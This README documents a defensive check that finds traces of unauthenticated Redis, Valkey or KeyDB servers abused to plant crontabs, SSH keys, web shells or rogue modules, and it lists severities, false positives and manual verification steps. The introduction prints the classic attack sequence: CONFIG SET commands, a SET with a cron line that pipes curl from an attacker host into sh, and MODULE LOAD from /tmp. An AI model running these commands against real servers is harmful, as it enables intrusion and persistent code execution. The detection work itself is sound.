# redis-abuse

Looks for what is left behind when someone reaches a **Redis** (or Valkey,
KeyDB) server that has no password and makes it **write files**: a database
dump where a cron job or an SSH key belongs, settings that point the server
at such a place, and odd modules loaded into a running server.

ATT&CK: [T1190](https://attack.mitre.org/techniques/T1190/) (Exploit
Public-Facing Application),
[T1053.003](https://attack.mitre.org/techniques/T1053/003/) (Scheduled
Task/Job: Cron), [T1098.004](https://attack.mitre.org/techniques/T1098/004/)
(Account Manipulation: SSH Authorized Keys).

A Redis server that answers on the network without a password is one of the
most common ways coin miners and botnets get onto Linux servers (RedisRaider,
P2PInfect, Kinsing, HeadCrab and many unnamed ones). The attack has looked
the same for ten years:

```text
CONFIG SET dir /var/spool/cron          (or /root/.ssh, /etc/cron.d)
CONFIG SET dbfilename root              (or authorized_keys)
SET x "\n\n*/2 * * * * curl -fsSL http://.../i.sh | sh\n\n"
SAVE
```

Redis then writes its database dump (an "RDB" file) as root's crontab. Cron
skips the binary parts it cannot read and runs the line in between; sshd does
the same with a key. Newer variants load a module (`MODULE LOAD /tmp/exp.so`),
often after making Redis fetch it from the attacker's server through
replication (`SLAVEOF`/`REPLICAOF`): a module is a library that runs commands
inside the server.

The check **never connects to Redis**. It only reads files and `/proc`.

## What it reads

**1. Files that are a Redis dump but lie where no database belongs.** A dump
starts with `REDIS` and four digits (`VALKEY` and three digits since Valkey
9), followed by fields named `redis-ver` and `redis-bits`.

| Place | Files looked at |
| --- | --- |
| Cron | `/etc/crontab`, `/etc/anacrontab` and every file (hidden ones too) directly in `/etc/cron.d`, `/var/spool/cron`, `/var/spool/cron/crontabs`, `/var/spool/cron/tabs`, `/etc/cron.{hourly,daily,weekly,monthly}` |
| SSH | every file directly in the `.ssh` directory of every home directory (`/etc/passwd` homes, service accounts included; `/root`; directories under `/home` that no account uses), in `/etc/ssh` and in its subdirectories (`/etc/ssh/authorized_keys/<user>`) |
| System | every file directly in `/etc`, `/etc/sudoers.d`, `/etc/profile.d`, `/etc/init.d`, `/etc/rc.d`, `/etc/systemd/system`, `/etc/ld.so.conf.d`, `/etc/pam.d` |
| Home directories | files directly in a home directory (not the system directories some service accounts have as home, such as `/usr/sbin`) whose name something else reads or runs: `root`, `crontab`, `authorized_keys`, `passwd`, `.bashrc`, `.profile`, `.zshenv`, `.htaccess`, `rc.local`, `ld.so.preload`, ... or ending in `.php`, `.sh`, `.so`, `.py`, ... |
| Web roots | script files (`.php`, `.phtml`, `.jsp`, `.sh`, `.cgi`, ...) up to four levels below `/var/www`, `/srv/www`, `/srv/http`, `/usr/share/nginx/html`, `/usr/local/nginx/html`, `/usr/local/apache2/htdocs`, `/opt/lampp/htdocs`, `/www/wwwroot`, `/home/wwwroot` |

Cron and SSH files are read up to 1 MiB and count as a dump when they start
with the header **or** contain the `redis-ver`/`redis-bits` fields anywhere
(with the two bytes that precede them in a real dump, so a script that
mentions "redis-version" is not one). Elsewhere the first 64 bytes decide.
The readable text between the binary parts is searched for a cron job line,
an SSH public key and script code; what is found is shown as evidence (one
line each, shortened, passwords in URLs replaced).

**2. Redis configuration.** `/etc/redis*.conf`, `*.conf` in `/etc/redis`,
`/etc/valkey`, `/etc/keydb` (and one level below), `/usr/local/etc/redis*`,
`/usr/local/etc/valkey*`, `/usr/local/etc/keydb*`; the usual places of installs
from source (`/usr/local/redis*`, `/opt/redis*`, `/opt/valkey*`, `/opt/keydb*`
and their `etc` and `conf` directories); files named `*.conf` on the
`ExecStart=` line of a systemd unit that starts `redis-server`,
`valkey-server` or `keydb-server`; files named on the command line of a
running server; files named `redis*.conf`, `valkey*.conf`, `keydb*.conf`,
`<port>.conf` or `sentinel*.conf` in a running server's working directory, next
to its program and in `../`, `../etc`, `../conf` from there (a server's process
title does not name its configuration file); and the files they `include`. A
`dir` that is a symbolic link is judged by where it leads. The settings that matter are
`dir` and `dbfilename` (where the dump goes) and `loadmodule`; the last `dir`
and `dbfilename` win, as in Redis. `CONFIG REWRITE` writes the running
settings back into the file, so an attacker's change survives there (often
after the attack tool calls it, sometimes when a Sentinel or an administrator
does). Passwords (`requirepass`, `masterauth`, ACL rules) are read to know
whether one is set and never shown.

Also the directories the server can write to (`/var/lib/redis`,
`/var/lib/valkey`, `/var/lib/keydb`, `/var/log/redis`, `/var/log/valkey`,
`/var/log/keydb` and every absolute `dir` of a configuration): compiled
programs (ELF files) lying directly in them.

**3. Running servers** (needs `/proc`; skipped quietly on an offline disk or
with `--proc -`). Processes named `redis-server`, `valkey-server`,
`keydb-server` (and the `-sentinel` forms): their working directory
(`/proc/PID/cwd`, which is where the server saves), the files mapped as
program code (`/proc/PID/maps`), and for servers on the scanned system the
addresses they listen on (`/proc/net/tcp*` with `/proc/PID/fd`; without root
the address in the process title, `redis-server *:6379`).

Servers in **containers** have their configuration in another root file
system, so part 2 does not cover them and no "open to the network" finding is
made for them. Their working directory and loaded code are judged by the
paths `/proc` shows and the finding is marked `container: yes`.

Bounded: 2000 entries per directory, 20000 per web root, 50 configuration
files of 1 MiB, 200 findings. Parts 1 and 2 work the same on an offline disk
(`--root`). Without root, files and directories that cannot be read (root's
crontab, `/root/.ssh`, `/etc/redis`, another user's `/proc/PID/maps`) are
counted in a note; the check never treats them as clean.

## What it reports

| Finding | Severity | Why |
| --- | --- | --- |
| Redis dump in place of a cron file or in a cron directory | Suspicious | Cron files are text. Nothing normal saves a database here; cron runs the job line inside. |
| Redis dump in an `.ssh` directory or `/etc/ssh` (as `authorized_keys` or under any name) | Suspicious | sshd accepts the key inside the dump. |
| Redis dump directly in `/etc` or one of the system directories | Suspicious | The text inside is read as account data, a sudo rule, a login or boot script. |
| ... the same, but the file is named `*.rdb` | Review | Named as what it is: a copy someone put there, or a server started from that directory. |
| Redis dump in a home directory named like a file that is read or run (`.bashrc`, `authorized_keys`, `x.sh`) | Suspicious | |
| Redis dump saved as a script in a web root (`shell.php`) | Suspicious | A web shell: the web server runs the code stored in the database. |
| Configuration: `dir` is a cron directory, an `.ssh` directory, `/etc/ssh`, `/etc` itself or a system directory (`/etc/sudoers.d`, `/etc/profile.d`, `/etc/init.d`, `/etc/systemd`, ...) | Suspicious | The attacker's `CONFIG SET dir` was saved. |
| Configuration: `dbfilename` is `root`, `crontab`, `authorized_keys`, `passwd`, `.bashrc`, ... or ends in `.php`, `.sh`, `.so`, ... | Suspicious | No database dump has such a name, whatever the directory. |
| Configuration: `dir` is `/root` or a web root, with an ordinary file name | Review | Usually Redis started by hand from there; also a place attackers use. |
| Configuration: `loadmodule` from `/tmp`, `/var/tmp`, `/dev/shm` or a hidden path | Suspicious | Real modules are installed under `/usr/lib`, `/usr/local/lib`, `/opt`. |
| Configuration: `loadmodule` from Redis's own data directory | Review | The server could have written the file itself (module fetched through replication). |
| The dump file of a configuration (`dir`/`dbfilename`, default `dump.rdb`), or any `*.rdb` file in such a directory, is a compiled program | Suspicious | What a module sent through replication looks like on disk. |
| Another compiled program in a data or log directory, not from a package (any ELF file in `/var/lib/redis`, `/var/log/redis` and the Valkey and KeyDB ones; `*.so` in other configured directories) | Review | Redis keeps only database files there. |
| Running server whose working directory is a cron, `.ssh` or system directory | Suspicious | The server is pointed there right now; the next save plants the file. |
| Running server (not in a container) whose working directory is `/root` or a web root | Review | Started by hand there; the dump lands among files that are run. |
| Running server with code loaded from a temporary or hidden path, from memory only (`memfd`), or from a file in or below its data directory that was deleted or that belongs to the non-root user the server runs as | Suspicious | A module the attacker loaded. |
| Running server with code loaded from a directory for logs, runtime files, queues, settings or web pages (`/var/log`, `/run`, `/var/spool`, `/var/cache`, `/etc`, `/var/www`, `/dev`, `/boot`, ...) | Suspicious | The service account can write to `/var/log/redis` and `/run/redis` too; pointing `dir` there for the load and back again hides it from the working directory. |
| Running server with code loaded from a deleted file outside the library directories (`/usr`, `/lib*`, `/opt`, `/snap`, ...) | Suspicious | Attack tools delete the module once it is loaded. System libraries replaced by a package update (shown as deleted under `/usr/lib`) are not counted. |
| Running server with code loaded from another file in or below its data directory | Review | |
| Running server (not in a container) with code loaded from a file elsewhere that belongs to the non-root user the server runs as | Review | The server could have written it. Normal for a Redis built and run under one account. |
| Running server that listens on a non-loopback address while its configuration sets no password and protected mode is off | Review | **A misconfiguration, not a trace.** It is how these attacks get in. |

The last finding needs the server's configuration file, and `/proc` does not
say which one a server was started with once Redis has set its process title.
The check therefore takes the files the command line names, else every
configuration of the scanned system for the same port, and reports only when
all of them agree. "No password" means no `requirepass`, no `aclfile` and no
`user default` rule with a password. "Protected mode is off" means
`protected-mode no`, or, for a server older than version 7, any `bind` line:
those versions ignore protected mode once a bind address is set. The version
is read from the header of the server's own dump file; when it is not known,
protected mode is taken to work.

Evidence: for dumps `header` (`REDIS0011`), `redis_version`, `size`,
`modified`, `owner` (the user Redis ran as) and `cron_line`, `ssh_key`,
`code` when found; for configuration `config`, `dir`, `dbfilename`, `line`,
`saved_by` (when the line stands in the block `CONFIG REWRITE` appends),
`module`, `exists`, `package`; for processes `pid`, `program`, `user`,
`working_directory`, `library`, `deleted`, `listens_on`, `container`.

A dump in a cron or key file is usually reported by the
[cron](../cron/README.md) or [ssh-keys](../ssh-keys/README.md) check as well
(the job line or key inside it). This check says how it got there.

Grades are never lowered because a path or name looks like known software.
The only package test is for compiled programs in a data directory: a file
the package database lists is not reported.

What the check cannot see:

- **A clean file.** An attacker who controls the server Redis replicates from
  can make it write any bytes, so a crontab or key file written that way has
  no dump header, and so has one the attacker tidied up afterwards. Those are
  for the [cron](../cron/README.md) and [ssh-keys](../ssh-keys/README.md)
  checks. What stays for this check is the configuration (if it was saved)
  and the running server's working directory.
- **A module that was unloaded again**, with its file removed.
- **A server started with command-line options only** (no configuration
  file): its working directory and loaded code are judged, "open to the
  network" is not.
- **What happened inside a container**: files and settings there are not
  read.
- Text stored deeper than 1 MiB into a dump is not shown as evidence (the
  file is still reported).

## Common false positives

- **`dump.rdb` kept or copied somewhere unusual.** A dump in a home
  directory, a web directory or under `/etc/redis` is not reported unless its
  name is one that gets read or run. A file named `*.rdb` directly in `/etc`
  is a Review.
- **Redis started by hand** (`redis-server` typed in a shell in `/root` or in
  a project under `/var/www`): Review for the working directory, and for the
  `dir` line if the settings were saved later. Give Redis a data directory of
  its own.
- **Redis on a private network without a password** (`bind 10.0.0.5`,
  `protected-mode no`): Review. If only your own servers can reach the port
  this is a choice, but anyone who gets into one of them gets this server too.
- **A module kept next to the data** (`/var/lib/redis/redisearch.so`):
  Review. Move it to `/usr/local/lib` or `/opt`.

On clean Debian 12, Ubuntu 24.04, Rocky 9 and Alma 9 images, also with the
typical server packages installed, and with the distribution's `redis`
package installed and running with its default configuration, the check
reports nothing.

## Verify by hand

```sh
sudo head -c 600 /var/spool/cron/crontabs/root | cat -v     # "REDIS0011..." = a dump, not a crontab
sudo grep -a -o '[[:print:]]\{8,\}' /root/.ssh/authorized_keys   # the readable parts
sudo grep -nE '^[[:space:]]*(dir|dbfilename|loadmodule|bind|protected-mode)[[:space:]]' /etc/redis/redis.conf
sudo ls -l /proc/$(pidof redis-server)/cwd                  # where the server saves right now
sudo grep -E ' r-xp .*/' /proc/$(pidof redis-server)/maps   # program code it has loaded
redis-cli CONFIG GET dir; redis-cli CONFIG GET dbfilename; redis-cli MODULE LIST
sudo ss -ltnp | grep -E 'redis|valkey|keydb'                # 127.0.0.1 only?
```

If a dump is found in a cron or key file, treat the server as broken into:
the job or key in it has most likely been used already (look at the file's
`modified` time and at what the job downloads). Remove the file, then close
the way in: set `requirepass` (or ACL users), `bind` Redis to `127.0.0.1` or
a private address, keep `protected-mode yes`, block the port in the firewall,
and do not run Redis as root. Restore `dir` and `dbfilename`
(`CONFIG SET`, then `CONFIG REWRITE`, or edit the file and restart).
